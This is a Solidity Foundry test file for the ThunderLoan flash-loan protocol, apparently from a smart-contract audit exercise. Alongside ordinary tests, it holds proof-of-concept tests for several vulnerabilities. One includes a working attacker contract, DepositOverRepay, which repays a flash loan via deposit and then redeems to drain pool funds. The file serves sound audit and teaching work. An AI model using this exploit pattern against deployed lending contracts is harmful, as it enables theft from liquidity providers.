// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Test, console} from "forge-std/Test.sol";
import {BaseTest, ThunderLoan} from "./BaseTest.t.sol";
import {AssetToken} from "../../src/protocol/AssetToken.sol";
import {MockFlashLoanReceiver} from "../mocks/MockFlashLoanReceiver.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract ThunderLoanTest is BaseTest {
    uint256 constant AMOUNT = 10e18;
    uint256 constant DEPOSIT_AMOUNT = AMOUNT * 100;
    address liquidityProvider = address(123);
    address user = address(456);
    MockFlashLoanReceiver mockFlashLoanReceiver;

    function setUp() public override {
        super.setUp();
        vm.prank(user);
        mockFlashLoanReceiver = new MockFlashLoanReceiver(address(thunderLoan));
    }

    function testInitializationOwner() public {
        assertEq(thunderLoan.owner(), address(this));
    }

    function testSetAllowedTokens() public {
        vm.prank(thunderLoan.owner());
        thunderLoan.setAllowedToken(tokenA, true);
        assertEq(thunderLoan.isAllowedToken(tokenA), true);
    }

    function testOnlyOwnerCanSetTokens() public {
        vm.prank(liquidityProvider);
        vm.expectRevert();
        thunderLoan.setAllowedToken(tokenA, true);
    }

    function testSettingTokenCreatesAsset() public {
        vm.prank(thunderLoan.owner());
        AssetToken assetToken = thunderLoan.setAllowedToken(tokenA, true);
        assertEq(
            address(thunderLoan.getAssetFromToken(tokenA)),
            address(assetToken)
        );
    }

    function testCantDepositUnapprovedTokens() public {
        tokenA.mint(liquidityProvider, AMOUNT);
        tokenA.approve(address(thunderLoan), AMOUNT);
        vm.expectRevert(
            abi.encodeWithSelector(
                ThunderLoan.ThunderLoan__NotAllowedToken.selector,
                address(tokenA)
            )
        );
        thunderLoan.deposit(tokenA, AMOUNT);
    }

    modifier setAllowedToken() {
        vm.prank(thunderLoan.owner());
        thunderLoan.setAllowedToken(tokenA, true);
        _;
    }

    function testDepositMintsAssetAndUpdatesBalance() public setAllowedToken {
        tokenA.mint(liquidityProvider, AMOUNT);

        vm.startPrank(liquidityProvider);
        tokenA.approve(address(thunderLoan), AMOUNT);
        thunderLoan.deposit(tokenA, AMOUNT);
        vm.stopPrank();

        AssetToken asset = thunderLoan.getAssetFromToken(tokenA);
        assertEq(tokenA.balanceOf(address(asset)), AMOUNT);
        assertEq(asset.balanceOf(liquidityProvider), AMOUNT);
    }

    modifier hasDeposits() {
        vm.startPrank(liquidityProvider);
        tokenA.mint(liquidityProvider, DEPOSIT_AMOUNT);
        tokenA.approve(address(thunderLoan), DEPOSIT_AMOUNT);
        thunderLoan.deposit(tokenA, DEPOSIT_AMOUNT);
        vm.stopPrank();
        _;
    }

    function testFlashLoan() public setAllowedToken hasDeposits {
        uint256 amountToBorrow = AMOUNT * 10;
        uint256 calculatedFee = thunderLoan.getCalculatedFee(
            tokenA,
            amountToBorrow
        );
        vm.startPrank(user);
        tokenA.mint(address(mockFlashLoanReceiver), AMOUNT);
        thunderLoan.flashloan(
            address(mockFlashLoanReceiver),
            tokenA,
            amountToBorrow,
            ""
        );
        vm.stopPrank();

        assertEq(
            mockFlashLoanReceiver.getbalanceDuring(),
            amountToBorrow + AMOUNT
        );
        assertEq(
            mockFlashLoanReceiver.getBalanceAfter(),
            AMOUNT - calculatedFee
        );
    }

    function test_depositInsteadOfRepayStealsFunds()
        public
        setAllowedToken
        hasDeposits
    {
        uint256 amountToBorrow = 50e18;
        uint256 fee = thunderLoan.getCalculatedFee(tokenA, amountToBorrow);

        DepositOverRepay attacker = new DepositOverRepay(address(thunderLoan));
        tokenA.mint(address(attacker), fee); // el atacante solo aporta la fee

        AssetToken assetToken = thunderLoan.getAssetFromToken(tokenA);
        uint256 poolBefore = tokenA.balanceOf(address(assetToken));

        vm.startPrank(user);
        thunderLoan.flashloan(address(attacker), tokenA, amountToBorrow, "");
        attacker.redeemMoney();
        vm.stopPrank();

        console.log("Atacante aporto (fee):     ", fee);
        console.log(
            "Atacante termina con:      ",
            tokenA.balanceOf(address(attacker))
        );
        console.log("AssetToken antes:          ", poolBefore);
        console.log(
            "AssetToken despues:        ",
            tokenA.balanceOf(address(assetToken))
        );

        assertGt(tokenA.balanceOf(address(attacker)), amountToBorrow + fee);
    }

    function test_depositInflatesExchangeRateAndBlocksRedeem()
        public
        setAllowedToken
        hasDeposits
    {
        AssetToken assetToken = thunderLoan.getAssetFromToken(tokenA);

        uint256 lpAssetTokens = assetToken.balanceOf(liquidityProvider);
        uint256 rate = assetToken.getExchangeRate();
        uint256 owed = (lpAssetTokens * rate) /
            assetToken.EXCHANGE_RATE_PRECISION();
        uint256 held = tokenA.balanceOf(address(assetToken));

        console.log("AssetTokens del LP:            ", lpAssetTokens);
        console.log("Exchange rate:                 ", rate);
        console.log("Lo que redeem intentara enviar:", owed);
        console.log("Subyacente real en AssetToken: ", held);

        assertGt(owed, held); // la contabilidad promete mas de lo que hay

        vm.prank(liquidityProvider);
        vm.expectRevert("ERC20: transfer amount exceeds balance");
        thunderLoan.redeem(tokenA, type(uint256).max);
    }

    function test_removingAllowedTokenLocksLpFunds()
        public
        setAllowedToken
        hasDeposits
    {
        AssetToken oldAssetToken = thunderLoan.getAssetFromToken(tokenA);

        // 1. The owner removes tokenA while LPs still have funds deposited
        vm.prank(thunderLoan.owner());
        thunderLoan.setAllowedToken(tokenA, false);

        // 2. The LP can no longer redeem: the modifier reverts
        vm.prank(liquidityProvider);
        vm.expectRevert(
            abi.encodeWithSelector(
                ThunderLoan.ThunderLoan__NotAllowedToken.selector,
                address(tokenA)
            )
        );
        thunderLoan.redeem(tokenA, type(uint256).max);

        // 3. Re-allowing the token deploys a NEW, empty AssetToken; the old one is orphaned
        vm.prank(thunderLoan.owner());
        AssetToken newAssetToken = thunderLoan.setAllowedToken(tokenA, true);

        console.log(
            "Funds in old AssetToken:",
            tokenA.balanceOf(address(oldAssetToken))
        );
        console.log(
            "Funds in new AssetToken:",
            tokenA.balanceOf(address(newAssetToken))
        );

        assertTrue(address(newAssetToken) != address(oldAssetToken));
        assertEq(tokenA.balanceOf(address(oldAssetToken)), DEPOSIT_AMOUNT); // locked
        assertEq(tokenA.balanceOf(address(newAssetToken)), 0); // empty
        assertEq(newAssetToken.balanceOf(liquidityProvider), 0); // LP has no claim on it
    }
}

contract DepositOverRepay {
    ThunderLoan thunderLoan;
    IERC20 s_token;

    constructor(address _thunderLoan) {
        thunderLoan = ThunderLoan(_thunderLoan);
    }

    function executeOperation(
        address token,
        uint256 amount,
        uint256 fee,
        address,
        bytes calldata
    ) external returns (bool) {
        s_token = IERC20(token);
        // "Devuelve" el préstamo con deposit en lugar de repay
        IERC20(token).approve(address(thunderLoan), amount + fee);
        thunderLoan.deposit(IERC20(token), amount + fee);
        return true;
    }

    function redeemMoney() external {
        thunderLoan.redeem(s_token, type(uint256).max);
    }
}
